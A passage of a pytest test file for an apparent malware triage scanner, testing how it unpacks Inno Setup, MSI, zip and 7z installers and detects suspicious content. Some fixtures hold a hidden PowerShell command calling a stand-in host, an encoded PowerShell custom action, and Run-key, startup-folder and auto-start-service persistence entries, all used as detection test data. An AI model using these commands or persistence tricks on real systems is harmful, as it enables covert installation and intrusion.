    installer, found = _read_inno(_inno(files, version, solid=solid, calls=(1, 3)))
    assert [(name, body) for name, body, _ in found] == files
    assert all(sound for *_, sound in found)
    assert installer.engine() == _STUB
    assert "powershell -w hidden" in installer.text and "https://a.example/inno" in installer.text
    if version < "6":
        assert [f[:2] for f in _read_inno(_inno(files, version, unicode=False))[1]] == files


@pytest.mark.parametrize("packed", list(_INNO_PACKED))
def test_each_compression_of_inno_setup_is_known_by_how_it_starts(packed):
    for solid in (True, False):
        found = _read_inno(_inno(_INSTALLED, packed=packed, solid=solid))[1]
        assert [(n, b, s) for n, b, s in found] == [(n, b, True) for n, b in _INSTALLED]


def test_a_name_is_believed_only_beside_another_entry():
    one = [("only.exe", _HELD)]
    assert _read_inno(_inno(one))[1][0][0] == "only.exe"            # the uninstaller's follows
    assert _read_inno(_inno(one, uninstaller=False))[1][0][0] == "file 1"
    # Not every path starts with a folder of the installer's own.
    odd = _inno(_INSTALLED[:1], uninstaller=False)
    assert _read_inno(odd)[1][0][0] == "file 1"


def test_files_of_an_installer_that_are_not_read_are_said_to_be(write):
    report = analyse(write("a.exe", _inno(_INSTALLED, solid=False, encrypted=(1,))))
    assert report.data["archive"]["encrypted_members"] == 1
    names = {c.path.split("inno/")[-1] for c in report.children}
    assert names == {"installer script.txt", "setup engine.exe", "readme.txt", "last.dat"}
    apart = analyse(write("b.exe", _inno(_INSTALLED, solid=False, away=(0, 2))))
    assert "2 of the installer's files are in another file" in " ".join(apart.thin().values())
    assert len(apart.children) == 3


def test_a_file_that_is_not_what_its_hash_says_is_read_and_counted(write):
    def spoil(overlay, data):
        overlay[100] ^= 1       # in the first file, which is stored
        return overlay
    program = _inno(_INSTALLED, packed="stored", spoil=spoil)
    assert [sound for *_, sound in _read_inno(program)[1]] == [False, True, True]
    assert analyse(write("a.exe", program)).data["archive"]["unsound_members"] == 1


@needs_pefile
def test_random_bytes_beside_an_installers_files_are_not_its_own(write):
    """The table's length used to account for all that was in it."""
    ordinary = _inno([("a.txt", _TEXT), ("b.zip", _zip_bytes([("n.bin", _BLOB)]))])
    assert "unexplained_overlay" not in _pe_keys(analyse(write("a.exe", ordinary)))
    for spoil in (lambda overlay, data: overlay + _BLOB,):
        report = analyse(write("b.exe", _inno([("a.txt", _TEXT)], spoil=spoil)))
        assert _pe_keys(report)["unexplained_overlay"]["severity"] == "medium"
    hidden = analyse(write("c.exe", _inno([("a.bin", _BLOB), ("b.txt", _TEXT)], solid=False, encrypted=(0,))))
    assert _pe_keys(hidden)["unexplained_overlay"]["severity"] == "medium"


@needs_pefile
def test_an_inno_setup_installer_is_opened_under_the_budget(write):
    junk = [(f"{n}.txt", b"x" * 3000) for n in range(40)]
    program = _inno(junk + [("setup.exe", _HELD)])
    for limit in ({"archive_max_entries": 16}, {"archive_max_total_bytes": 60_000}):
        report = analyse(write("a.exe", program), config={**DEFAULT_CONFIG, **limit})
        assert _sha256_of(_HELD) in {c.data["hashes"]["sha256"] for c in report.children}
        assert report.data["archive"]["truncated"] is True
        assert report.data["archive"]["unopened_files"] == 0
    few = analyse(write("b.exe", _inno([(f"{n}.exe", b"MZ%d" % n) for n in range(9)])),
                  config={**DEFAULT_CONFIG, "archive_max_entries": 6})
    assert few.data["archive"]["unopened_files"] == 5       # the script and the engine took two


def test_an_inno_setup_installer_survives_anything(write):
    rng = random.Random(80)
    for version in ("5.2.3", "6.0.0", "7.0.0"):
        program = _inno(_INSTALLED[:2], version, solid=False)
        start = installers_module.overlay_start(bytes_reader(program))
        for _ in range(40):
            spoiled = bytearray(program)
            for _ in range(rng.randrange(1, 5)):
                spoiled[rng.randrange(start, len(spoiled))] = rng.randrange(256)
            report = analyse(write("a.exe", bytes(spoiled)))
            assert not report.is_unfinished and "archive" not in report.errors
    # Lengths and a dictionary nobody could mean.
    row = struct.pack("<iiIqqq", 0, 0, 0, 0, 1 << 60, 4) + bytes(38)
    big = bytearray(_inno_block(row))
    installer = inno_module.Installer.__new__(inno_module.Installer)
    installer._data, installer.end = 10, 1000
    assert installer._rows(row)[0].size == 1 << 60          # read only as far as there is data
    with pytest.raises(inno_module.Unreadable):
        installer._rows(row + b"x")
    with pytest.raises(inno_module.Unreadable):
        list(inno_module._unpacked(iter([b"\x5d\x00\x00\x00\x7f\x00" + bytes(big[:90])])))


def test_two_names_for_the_same_bytes_are_two_files():
    files = [("a.bin", _HELD), ("b.txt", _TEXT), ("c.bin", b"")]
    found = _read_inno(_inno(files, same=(2,)))[1]
    assert sorted(found) == [("a.bin", _HELD, True), ("b.txt", _TEXT, True), ("c.bin", _HELD, True)]


def test_a_description_that_is_damaged_or_encrypted_is_said_to_be(write):
    def spoil(at):
        def change(overlay, data):
            overlay[data + at] ^= 1
            return overlay
        return change
    for at in (64 + 9 + 4 + 50, 64 + 9 + 1):       # in the first piece, and its checksum
        program = _inno(_INSTALLED, spoil=spoil(at))
        with pytest.raises(inno_module.Unreadable, match="checksum"):
            inno_module.Installer(bytes_reader(program), len(program))
    sealed = analyse(write("a.exe", _inno(_INSTALLED, "6.5.1", sealed=True)))
    assert any(f["key"] == "archive_encrypted" for f in sealed.findings)
    # A block that says it is longer than the file, or packed in a third way.
    for head in (struct.pack("<IB", 1000, 1), struct.pack("<IB", 5, 2)):
        block = struct.pack("<I", zlib.crc32(head)) + head + bytes(60)
        assert inno_module._stored(bytes_reader(block), 0, len(block), False) is None
    for start in (b"\x78\x00" + bytes(20), b"\xff" * 20):
        with pytest.raises((inno_module.Unreadable, lzma.LZMAError)):
            list(inno_module._unpacked(iter([start])))


def test_a_row_that_points_past_the_program_is_in_no_layout():
    installer = inno_module.Installer.__new__(inno_module.Installer)
    installer._data, installer.end = 10, 1000
    row = lambda packed: struct.pack("<iiIqqq", 0, 0, 0, 0, 5, packed) + bytes(38)
    assert len(installer._rows(row(900))) == 1
    with pytest.raises(inno_module.Unreadable):
        installer._rows(row(1000))


def test_the_engine_is_put_back_only_as_far_as_its_checksum_says():
    engine = b"MZ" + _CALLING
    for rewritten in (True, False):
        program = _inno(_INSTALLED[:1], engine=engine, engine_calls=rewritten)
        assert _read_inno(program)[0].engine() == engine


def test_what_cannot_be_read_is_not_asked_for():
    program = _inno(_INSTALLED, solid=False, encrypted=(0,), away=(1,))
    assert [name for name, *_ in _read_inno(program)[1]] == ["last.dat"]


def test_an_installer_that_takes_too_long_is_left(monkeypatch):
    program = _inno([(f"{n}.txt", b"text" * 100_000) for n in range(4)])
    installer = inno_module.Installer(bytes_reader(program), len(program))
    assert len(list(installer.contents(lambda f: True, lambda: True))) == 1


# Ordinary things that were held.

def _cut_page(pictures, wide=True):
    """A web page as .NET keeps it: strings of 1,024 letters, each after its length."""
    out = b""
    for picture in pictures:
        page = '<div class="stackerror">\r\n <img src="data:image/png;base64,' + base64.b64encode(
            picture).decode() + '" alt="a picture of nothing at all" />\r\n'
        for at in range(0, len(page), 1024):
            piece = page[at:at + 1024].encode("utf-16-le")
            out += struct.pack(">H", 0x8000 | len(piece) + 1) + piece + b"\x00"
    return out


def test_a_picture_cut_into_strings_is_a_picture():
    noise = [random.Random(n).randbytes(12_000) for n in (81, 82)]
    pages = _cut_page([build_png(zlib.compress(n)) for n in noise])
    assert _runs(bytes(500) + pages + bytes(500))[0]["payloads"] == 0
    # The same cut around what is no picture.
    assert _runs(bytes(500) + _cut_page(noise) + bytes(500))[0]["payloads"] >= 1


def test_a_list_of_hashes_in_order_is_no_payload():
    """What the C# compiler calls a program's constant arrays."""
    names = [hashlib.sha256(b"%d" % n).hexdigest().upper().encode() for n in range(300)]
    join = lambda names: bytes(500) + b"\x00".join(names) + bytes(500)
    assert _runs(join(names))[0]["payloads"] == 1
    assert _runs(join(sorted(names)))[0]["payloads"] == 0
    assert _runs(join(sorted(names[:120]) + sorted(names[120:])))[0]["payloads"] == 0
    beside = [b"A_%d" % n for n in range(8)] + [b"aa", b"ab", b"ac"]
    assert _runs(join(beside + sorted(names) + beside))[0]["payloads"] == 0
    many = [b"abc"] * 300
    assert encoded_module._between_edges(many + sorted(names)) == many + sorted(names)
    # A payload does not hide behind one.
    blob = [random.Random(84).randbytes(30).hex().upper().encode() for _ in range(1)] + [
        random.Random(n).randbytes(30).hex().upper().encode() for n in range(700)]
    assert _runs(join(sorted(names) + blob))[0]["payloads"] >= 1


def test_a_hot_window_is_not_unusual_for_the_header_in_it(write):
    noise = random.Random(83).randbytes(8192)
    program = build_pe(imports=DEMO_IMPORTS, sections=[(".text", SECTION_CODE, noise + _quiet(0x30000))])
    report = analyse(write("a.exe", program))
    assert _pe_hotspot(report)["severity"] == "low"


# What an MSI runs from its own tables.

def _msi_database(actions, properties=(), flags=False, wide_numbers=False, code_page=1252, rows=None):
    """The tables of an MSI that runs `actions`: (type, source, target)."""
    strings, number = [""], 3 if wide_numbers else 2

    def ref(text):
        if text not in strings:
            strings.append(text)
        return strings.index(text).to_bytes(number, "little")
    column = lambda values: b"".join(values)
    names = ["Action", "Type", "Source", "Target"] + ["ExtendedType"] * flags
    names = rows or names
    table = column(ref(f"a{n}") for n in range(len(actions)))
    table += column(struct.pack("<H", kind | 0x8000) for kind, _, _ in actions)
    table += column(ref(source) for _, source, _ in actions) + column(ref(target) for *_, target in actions)
    table += bytes(4 * len(actions)) if flags else b""
    tables = {
        "CustomAction": table,
        "Property": column(ref(k) for k, _ in properties) + column(ref(v) for _, v in properties),
        "_Columns": column(ref("CustomAction") for _ in names) + column(struct.pack("<H", n) for n in range(len(names)))
        + column(ref(n) for n in names) + bytes(2 * len(names))}
    pool = struct.pack("<I", code_page | 0x80000000 * wide_numbers)
    raw = [t.encode("utf-8" if code_page == 65001 else "cp1252") for t in strings[1:]]
    for body in raw:
        pool += struct.pack("<HHI", 0, 1, len(body)) if len(body) > 65535 else struct.pack("<HH", len(body), 1)
    return {**tables, "_StringPool": pool, "_StringData": b"".join(raw)}


_ACTIONS = [
    (34, "TARGETDIR", "cmd.exe /c echo one"), (37, "", "var a = 1; // script"), (38, "", "x = 1 ' vbs"),
    (50, "SHELL", "-c two"), (51, "Later", "three"), (53, "JS", ""), (54, "VBS", ""), (1, "Dll", "Entry"),
    (6, "Binary", "Main"), (0xC00 + 34, "TARGETDIR", "four"), (19, "", "an error message"), (2, "Exe", "five")]
_PROPERTIES = [("SHELL", "powershell.exe"), ("JS", "var b = 2;"), ("VBS", "y = 2")]


@pytest.mark.parametrize("settings", [{}, {"flags": True}, {"wide_numbers": True}, {"code_page": 65001}])
def test_what_a_package_runs_is_read_from_its_tables(settings):
    found = msi_module.actions(_msi_database(_ACTIONS, _PROPERTIES, **settings))
    assert found == [
        ("action 1.js", "var a = 1; // script"), ("action 2.vbs", "x = 1 ' vbs"), ("action 3.js", "var b = 2;"),
        ("action 4.vbs", "y = 2"), ("commands.txt", "cmd.exe /c echo one\npowershell.exe -c two\nthree\nfour\nfive")]
    # Whatever else is said of an action, with letters of any alphabet.
    word = "na\u00efve"
    assert msi_module.actions(_msi_database([(0x100 + 51, "", word), (0x40 + 37, "", "js")], **settings)) == [
        ("action 1.js", "js"), ("commands.txt", word)]
    long = "x" * 70_000
    assert msi_module.actions(_msi_database([(38, "", long), (34, "", "after")], **settings)) == [
        ("action 1.vbs", long), ("commands.txt", "after")]


def test_a_package_that_runs_a_script_from_a_table_is_held(write):
    def report(actions, **settings):
        tables = {"\u4840" + _msi_name(k): v for k, v in _msi_database(actions, **settings).items()}
        path = write("a.msi", bytes(_cfb({**tables, _msi_name("Binary.a"): b"small"}, ole_module._MSI_CLSIDS[0])[0]))
        return analyse(path)
    held = report([(34, "TARGETDIR", "powershell -w hidden -enc " + _ENCODED)])
    assert held.severity == "medium"
    assert [c.filename for c in held.children] == ["commands.txt", "Binary.a"]
    plain = report([(51, "A", "[TARGETDIR]"), (34, "TARGETDIR", "python.exe -m compileall")])
    assert plain.severity in ("info", "low")
    odd = report([(34, "TARGETDIR", "a")], rows=["one", "two", "three"])
    assert any("what it runs does not read" in note for note in odd.thin().values())
    assert [c.filename for c in odd.children] == ["Binary.a"]


# v0.7.42: an archive wherever it is, and what is left behind.

from maltriage import carve as carve_module
from maltriage import staging as staging_module


def _zip64(files):
    data = bytearray(_zip_bytes(files))
    end = data.rindex(b"PK\5\6")
    count, size, offset = struct.unpack_from("<HII", data, end + 10)
    longer = struct.pack("<4sQHHIIQQQQ", b"PK\6\6", 44, 45, 45, 0, 0, count, count, size, offset)
    longer += struct.pack("<4sIQI", b"PK\6\7", 0, end, 1)
    last = bytearray(data[end:])
    struct.pack_into("<HHII", last, 8, 0xFFFF, 0xFFFF, 0xFFFFFFFF, 0xFFFFFFFF)
    return bytes(data[:end]) + longer + bytes(last)


def _in_section(data, name=".data"):
    return build_pe(imports=DEMO_IMPORTS, sections=[
        (".text", SECTION_CODE, _quiet(0x400)), (name, SECTION_DATA, data + bytes(-len(data) % 512))])


_WORDS, _NOTHING = b"just some words. " * 40, [("a.txt", b"nothing here " * 30), ("lib.dll", _STUB)]
_PLACES = {
    "nsis after 512 bytes of nothing": lambda f: _STUB + bytes(512) + _nsis(f),
    "nsis after another": lambda f: _STUB + _nsis(_NOTHING) + _nsis(f),
    "7z after another": lambda f: _STUB + _build_7z(_NOTHING) + _build_7z(f),
    "7z after a zip": lambda f: _STUB + _zip_bytes(_NOTHING) + _build_7z(f),
    "zip before another": lambda f: _STUB + _zip_bytes(f) + _zip_bytes(_NOTHING),
    "zip after another": lambda f: _STUB + _zip_bytes(_NOTHING) + _zip_bytes(f),
    "zip before nsis": lambda f: _STUB + _zip_bytes(f) + _nsis(_NOTHING),
    "nsis after a zip": lambda f: _STUB + _zip_bytes(_NOTHING) + _nsis(f),
    "cabinet after text": lambda f: _STUB + _WORDS + build_cab(f),
    "zip with 64-bit sizes": lambda f: _STUB + _zip64(f),
    "zip with text on both sides, in a section": lambda f: _in_section(_WORDS + _zip_bytes(f) + _WORDS),
    "7z in a section": lambda f: _in_section(_build_7z(f)),
    "7z as a resource": lambda f: build_pe(imports=DEMO_IMPORTS, resources=[(10, _build_7z(f))]),
    "msi as a resource": lambda f: build_pe(imports=DEMO_IMPORTS, resources=[(10, _behind("msi", f))]),
    "msi behind a program": lambda f: _STUB + _behind("msi", f),
    "tar.gz behind a program": lambda f: _STUB + gzip.compress(_tar_bytes(f)),
}


@pytest.mark.parametrize("place", list(_PLACES))
def test_an_archive_is_found_wherever_in_a_program_it_is(write, place):
    report = analyse(write("a.exe", _PLACES[place](_INSTALLED)))
    found = [r.data["hashes"]["sha256"] for r in _all_reports(report)]
    assert {_sha256_of(d) for _, d in _INSTALLED} <= set(found)
    # Once: no archive is opened as part of another as well.
    assert found.count(_sha256_of(_HELD)) == 1


@pytest.mark.parametrize("pack", [
    gzip.compress, bz2.compress, lzma.compress, zlib.compress, lambda d: zlib.compress(d, 1), lambda d: zlib.compress(d, 9)])
def test_a_program_that_is_only_compressed_is_opened(write, pack):
    for program in (_STUB + pack(_HELD), _in_section(_WORDS + pack(_HELD) + _WORDS)):
        report = analyse(write("a.exe", program))
        assert [c.data["hashes"]["sha256"] for c in report.children] == [_sha256_of(_HELD)]
    # What is compressed and does not run is what most programs have in them.
    assert not analyse(write("b.exe", _STUB + pack(_TEXT * 9))).children
    assert not analyse(write("c.exe", _STUB + pack(b"MZ" + bytes(range(256)) * 9))).children


def test_a_program_deflated_into_a_resource_is_opened(write):
    """How Costura carries a .NET program's libraries."""
    program = build_pe(imports=DEMO_IMPORTS, resources=[(10, _raw_deflate(_HELD)), (10, _raw_deflate(_TEXT))])
    assert [c.data["hashes"]["sha256"] for c in analyse(write("a.exe", program)).children] == [_sha256_of(_HELD)]


def test_marks_with_nothing_behind_them_are_nothing(write):
    marks = b"".join(mark + bytes(60) for _, mark in carve_module._MARKS) + b"BZh91AY&SY\x78\x9c\x78\xda"
    report = analyse(write("a.exe", _in_section(marks * 50)))
    assert not report.children and "carve" not in report.errors


def test_when_there_are_too_many_marks_it_is_said(write, monkeypatch):
    monkeypatch.setattr(carve_module, "_MOST_TRIED", 20)
    report = analyse(write("a.exe", _STUB + (b"7z\xbc\xaf\x27\x1c" + bytes(26)) * 30 + _build_7z(_INSTALLED)))
    assert "more marks" in report.errors["carve"]
    monkeypatch.undo()
    monkeypatch.setattr(carve_module, "_MOST_FOUND", 5)
    report = analyse(write("b.exe", _STUB + build_cab([("a", b"x")]) * 9))
    assert "more marks" in report.errors["carve"] and len(report.children) == 5


def test_marks_across_two_reads_are_seen(monkeypatch):
    data = _STUB + bytes(3000) + _build_7z(_INSTALLED) + bytes(100) + zlib.compress(_HELD)
    whole = carve_module.find(bytes_reader(data), len(data), len(data))
    assert [f.kind for f in whole[0]] == ["7-Zip", "zlib"]
    where = [f.first for f in whole[0]]
    for size in (511, 1000, 4097, where[0] + 3, where[0] + 1, where[1] - 1, where[1] + 1):
        monkeypatch.setattr(carve_module, "_CHUNK", size)
        assert carve_module.find(bytes_reader(data), len(data), len(data)) == whole


def test_what_is_found_ends_where_it_does():
    for pack in (gzip.compress, bz2.compress, lzma.compress, zlib.compress):
        packed = pack(_HELD)
        data = _STUB + packed + bytes(5000)
        found, _ = carve_module.find(bytes_reader(data), len(data), len(data))
        assert [(f.first, f.end) for f in found] == [(len(_STUB), len(_STUB) + len(packed))]
    # A start that is spoiled, and a compound file that is no package.
    spoiled = bytearray(_build_7z(_INSTALLED))
    spoiled[8] ^= 1             # its checksum
    document = bytes(_cfb({"WordDocument": b"w" * 5000})[0])
    for body in (bytes(spoiled), document):
        data = _STUB + body
        assert carve_module.find(bytes_reader(data), len(data), len(data))[0] == []


def test_the_files_of_a_zip_with_64_bit_entries_are_placed():
    data = bytearray(_zip_bytes([("a.bin", _HELD)]))
    at = data.index(b"PK\1\2")
    stored, plain = struct.unpack_from("<II", data, at + 20)
    struct.pack_into("<II", data, at + 20, 0xFFFFFFFF, 0xFFFFFFFF)
    struct.pack_into("<H", data, at + 30, 20)
    data[at + 46 + 5:at + 46 + 5] = struct.pack("<HHQQ", 1, 16, plain, stored)
    struct.pack_into("<I", data, data.rindex(b"PK\5\6") + 12, 46 + 5 + 20)
    spans = installers_module.zip_spans(bytes_reader(bytes(data)), 0, len(data))
    assert (0, 30 + 5 + stored) in spans
    assert zipfile.ZipFile(io.BytesIO(bytes(data))).read("a.bin") == _HELD


def test_a_zip_counted_from_the_program_does_not_take_the_one_before_it(write):
    front = _STUB + _zip_bytes([("first.exe", _HELD)])
    data = bytearray(_zip_bytes(_NOTHING))
    for match in re.finditer(b"PK\1\2", bytes(data)):
        struct.pack_into("<I", data, match.start() + 42, struct.unpack_from("<I", data, match.start() + 42)[0] + len(front))
    end = data.rindex(b"PK\5\6") + 16
    struct.pack_into("<I", data, end, struct.unpack_from("<I", data, end)[0] + len(front))
    report = analyse(write("a.exe", front + bytes(data)))
    assert sorted(c.filename for c in report.children) == ["a.txt", "first.exe", "lib.dll"]


def test_a_program_in_a_program_keeps_its_own_archive(write):
    """Found from outside too, and left to it."""
    report = analyse(write("a.exe", _STUB + _in_section(_build_7z(_INSTALLED))))
    assert [c.filename for c in report.children] == ["program 1.exe"]
    assert len(report.children[0].children) == len(_INSTALLED)


def test_a_file_mailed_the_way_they_are_is_reached(write):
    msi = _msi({"Data.cab": build_cab([("setup.exe", _HELD)])})
    mailed = _zip_bytes([("disk.iso", build_iso([("setup.exe", _STUB + _build_7z([("a.msi", msi)]), False)]))])
    report = analyse(write("invoice.zip", mailed))
    assert _sha256_of(_HELD) in {r.data["hashes"]["sha256"] for r in _all_reports(report)}


def test_a_package_nobody_had_the_budget_to_open_is_not_a_payload(write):
    """What ran out says so. The last packages of a large installer were held."""
    package = _msi({"a.txt": b"quiet text. " * 20000, "b.zip": _zip_bytes([("a.bin", _BLOB)])})
    report = analyse(write("a.zip", _zip_bytes([("a.msi", package)])), config={**DEFAULT_CONFIG, "archive_max_entries": 1})
    assert [f["severity"] for f in _hotspot(report.children[0])] == ["low"]
    assert any("limit" in note for note in report.children[0].thin().values())


@pytest.mark.parametrize("system", ["elf", "macho"])
def test_an_archive_behind_any_program_is_opened(write, system):
    program = build_elf() if system == "elf" else b"\xcf\xfa\xed\xfe\x07\x00\x00\x01" + bytes(4096)
    for body in (_build_7z(_INSTALLED), _zip_bytes(_INSTALLED)):
        found = {r.data["hashes"]["sha256"] for r in _all_reports(analyse(write("a", program + body)))}
        assert _sha256_of(_HELD) in found


def test_what_is_packed_too_deep_to_open_is_held(write):
    body = _TEXT
    for _ in range(8):
        body = _zip_bytes([("a.zip", body)])
    report = analyse(write("a.zip", body))
    deepest = list(_all_reports(report))[-1]
    assert [f["severity"] for f in deepest.findings if f["key"] == "archive_too_deep"] == ["medium"]


def test_no_name_from_an_archive_is_in_the_envelope(write):
    report = analyse(write("a.zip", _zip_bytes([("../../marked-name.exe", _HELD)])))
    assert any("marked-name" in f["detail"] for f in report.findings)
    text = json.dumps(list(envelope_module.envelopes_for(report)))
    assert "archive_path_traversal" in text and "marked-name" not in text


def test_short_strings_are_asked_one_question_and_answer_as_before():
    """The quick check in front of the rules must let through all they want."""
    for hints in secrets_module._KNOWN_HINTS + (secrets_module._CONTEXT_HINTS,):
        for hint in hints:
            assert secrets_module._ANY_KNOWN.search(hint) or secrets_module._ANY_CONTEXT.search(hint.upper())
    for hints in strings_module._IOC_HINTS.values():
        assert all(strings_module._ANY_HINT.search(hint) for hint in hints)


# Stopped from outside.

def _leftover(root, name="maltriage-abcd1234", inner=("000001",), age=2):
    folder = root / name
    for part in inner:
        (folder / part).mkdir(parents=True)
        (folder / part / "a.exe").write_bytes(b"MZ")
    folder.mkdir(exist_ok=True)
    os.utime(folder, (time.time() - age * 86400,) * 2)
    return folder


def test_what_a_killed_scan_left_is_deleted_by_a_later_one(tmp_path):
    gone = [_leftover(tmp_path), _leftover(tmp_path, "maltriage-abcd1235", ("maltriage-zzzz0000",)),
            _leftover(tmp_path, "maltriage-abcd1236", ())]
    kept = [_leftover(tmp_path, "maltriage-abcd1237", age=0), _leftover(tmp_path, "maltriage-results"),
            _leftover(tmp_path, "maltriage-abcd1238", ("000001", "notes")), _leftover(tmp_path, "other-abcd1239")]
    (tmp_path / "maltriage-abcd1240").write_bytes(b"a file")
    assert staging_module.sweep(str(tmp_path), time.time()) == 3
    assert not any(path.exists() for path in gone) and all(path.exists() for path in kept)
    assert staging_module.sweep(str(tmp_path / "nowhere")) == 0


@pytest.mark.parametrize("jobs", ["1", "2"])
@pytest.mark.skipif(sys.platform == "win32", reason="Windows ends a process without asking it")
def test_a_scan_that_is_asked_to_end_leaves_nothing(tmp_path, jobs):
    samples, root = tmp_path / "in", tmp_path / "tmp"
    samples.mkdir()
    root.mkdir()
    for number in range(4):
        (samples / f"{number}.zip").write_bytes(_zip_bytes([(f"{n}.js", b"var a = %d; " % n * 4000) for n in range(300)]))
    running = subprocess.Popen([sys.executable, "-m", "maltriage.cli", "scan", str(samples), "-q", "-j", jobs],
                               env={**os.environ, "TMPDIR": str(root), "PYTHONPATH": str(Path(cli.__file__).parents[1])},
                               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    def left():
        # Not beside the folders: Python tries out a place for temporary files
        # by writing one there, and can be ended while it does.
        return [p for p in root.rglob("*/*") if p.is_file()]
    end = time.time() + 60
    while time.time() < end and not left():
        time.sleep(0.05)
    running.terminate()
    assert running.wait(30) != 0
    end = time.time() + 20
    while time.time() < end and left():
        time.sleep(0.1)
    assert not left()


def test_ctrl_c_ends_a_scan_with_a_word_and_not_a_traceback(tmp_path, monkeypatch, capsys):
    def stopped(*args, **kwargs):
        raise KeyboardInterrupt
    monkeypatch.setattr(cli, "analyse_directory", stopped)
    assert cli.main(["scan", str(tmp_path)]) == 2
    assert "stopped before it was finished" in capsys.readouterr().err


def _with_half_a_result(tmp_path):
    """Two processes at work, and the start of a result on the line whose end
    never comes: what one leaves that is ended while it is sending."""
    paths = []
    for number in range(6):
        paths.append(tmp_path / f"{number}.zip")
        paths[-1].write_bytes(_zip_bytes([(f"{n}.js", b"var a = %d; " % n * 3000) for n in range(200)]))
    try:
        pool = parallel_module._Pool(None, 2)
    except (OSError, ImportError, NotImplementedError):
        pytest.skip("processes cannot share work here")
    futures = [pool.submit(path) for path in paths]
    end = time.time() + 30
    while time.time() < end and len(parallel_module._processes(pool._inner)) < 2:
        time.sleep(0.05)
    os.write(pool._inner._result_queue._writer.fileno(), struct.pack("!i", 5000) + b"half of it")
    return pool, futures


@pytest.mark.skipif(sys.platform == "win32", reason="Windows sends a result whole or not at all")
def test_half_a_result_does_not_keep_a_scan_from_ending(tmp_path):
    """Ctrl+C with --jobs could wait for ever for the other half."""
    pool, _ = _with_half_a_result(tmp_path)
    ending = threading.Thread(target=pool.close, args=(True,), daemon=True)
    ending.start()
    ending.join(30)
    assert not ending.is_alive()


@pytest.mark.skipif(sys.platform == "win32", reason="Windows sends a result whole or not at all")
def test_a_process_that_dies_with_half_a_result_said_is_noticed(tmp_path, monkeypatch):
    """One the computer ends for want of memory, for instance."""
    monkeypatch.setattr(parallel_module, "_SILENCE", 0.5)
    pool, futures = _with_half_a_result(tmp_path)
    parallel_module._processes(pool._inner)[0].kill()
    found = []

    def asks():
        try:
            pool.result(futures[-1])
        except parallel_module.BrokenProcessPool:
            found.append("broken")
    asking = threading.Thread(target=asks, daemon=True)
    asking.start()
    asking.join(30)
    assert found == ["broken"]
    pool.close(now=True)


def test_files_given_up_on_are_ended_and_not_waited_for(tmp_path, monkeypatch):
    """Leaving the loop early is what Ctrl+C does to it."""
    ended, real = [], parallel_module._Pool._end
    monkeypatch.setattr(parallel_module._Pool, "_end", lambda pool: (ended.append(1), real(pool)))
    paths = []
    for number in range(6):
        paths.append(tmp_path / f"{number}.zip")
        paths[-1].write_bytes(_zip_bytes([(f"{n}.js", b"var a = %d; " % n * 3000) for n in range(200)]))
    before = set(staging_module._open)
    reports = parallel_module.analysed(paths, jobs=2)
    next(reports)
    mine = set(staging_module._open) - before
    if not mine:
        pytest.skip("processes cannot share work here, so there is only this one")
    reports.close()
    assert ended == [1]
    assert not any(Path(name).exists() for name in mine)
    assert staging_module._open == before and not staging_module.before_the_end


# v0.7.43: what a package sets to start later.

_TABLE_COLUMNS = {      # name: type, as an MSI writes it
    "Registry": [("Registry", 0x2D48), ("Root", 0x502), ("Key", 0xFFF), ("Name", 0x1FFF), ("Value", 0x1F00),
                 ("Component_", 0xD48)],
    "ServiceInstall": [("ServiceInstall", 0x2D48), ("Name", 0xDFF), ("DisplayName", 0x1FFF), ("ServiceType", 0x104),
                       ("StartType", 0x104), ("ErrorControl", 0x104), ("LoadOrderGroup", 0x1DFF), ("Dependencies", 0x1DFF),
                       ("StartName", 0x1DFF), ("Password", 0x1DFF), ("Arguments", 0x1DFF), ("Component_", 0xD48),
                       ("Description", 0x1FFF)],
    "Shortcut": [("Shortcut", 0x2D48), ("Directory_", 0xD48), ("Name", 0xF80), ("Component_", 0xD48), ("Target", 0xD48),
                 ("Arguments", 0x1DFF), ("Description", 0x1FFF), ("Hotkey", 0x1502), ("Icon_", 0x1D48),
                 ("IconIndex", 0x1502), ("ShowCmd", 0x1502), ("WkDir", 0x1D48)]}


def _msi_tables(rows, wide_numbers=False, shuffled=False):
    """The tables of an MSI holding `rows`: {table: [{column: value}]}."""
    strings, number = [""], 3 if wide_numbers else 2

    def ref(text):
        if text not in strings:
            strings.append(text)
        return strings.index(text).to_bytes(number, "little")
    out, described = {}, []
    for table, found in rows.items():
        body = b""
        for place, (name, kind) in enumerate(_TABLE_COLUMNS[table], start=1):
            described.append((table, place, name, kind))
            for row in found:
                value = row.get(name, "" if kind & 0x800 else 0)
                body += ref(value) if kind & 0x800 else (
                    struct.pack("<I", value + 0x80000000) if kind & 0xFF == 4 else struct.pack("<H", value + 0x8000))
        out[table] = body
    if shuffled:
        random.Random(5).shuffle(described)
    out["_Columns"] = (b"".join(ref(t) for t, *_ in described)
                       + b"".join(struct.pack("<H", p | 0x8000) for _, p, *_ in described)
                       + b"".join(ref(n) for _, _, n, _ in described)
                       + b"".join(struct.pack("<H", k | 0x8000) for *_, k in described))
    raw = [t.encode("cp1252") for t in strings[1:]]
    out["_StringPool"] = struct.pack("<I", 1252 | 0x80000000 * wide_numbers) + b"".join(
        struct.pack("<HH", len(body), 1) for body in raw)
    out["_StringData"] = b"".join(raw)
    return out


def _starting_msi(rows, **settings):
    tables = {"\u4840" + _msi_name(k): v for k, v in _msi_tables(rows, **settings).items()}
    return bytes(_cfb({**tables, _msi_name("Binary.a"): b"small"}, ole_module._MSI_CLSIDS[0])[0])


_RUN_KEY = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
_LATER = {
    "ServiceInstall": [{"Name": "a", "StartType": 2, "Arguments": "-service"}, {"Name": "b", "StartType": 3},
                       {"Name": "c", "StartType": 0}],
    "Shortcut": [{"Directory_": "StartupFolder", "Target": "[INSTALLDIR]a.exe", "Arguments": "/quiet", "ShowCmd": 7},
                 {"Directory_": "DesktopFolder", "Target": "Main", "Arguments": "--help", "IconIndex": -3},
                 {"Directory_": "DesktopFolder", "Target": "Main"}],
    "Registry": [{"Root": -1, "Key": _RUN_KEY, "Name": "a", "Value": "#%[INSTALLDIR]a.exe"},
                 {"Root": 2, "Key": "SOFTWARE\\WOW6432Node\\" + _RUN_KEY[9:].upper() + "ONCE\\", "Name": "b", "Value": "b.exe"},
                 {"Root": 2, "Key": _RUN_KEY, "Name": "+"}, {"Root": 2, "Key": _RUN_KEY + "\\deeper", "Name": "x", "Value": "x"},
                 {"Root": 2, "Key": "Software\\A\\Run", "Name": "x", "Value": "x"}]}


@pytest.mark.parametrize("settings", [{}, {"wide_numbers": True}, {"shuffled": True}])
def test_what_a_package_sets_to_start_later_is_counted(settings):
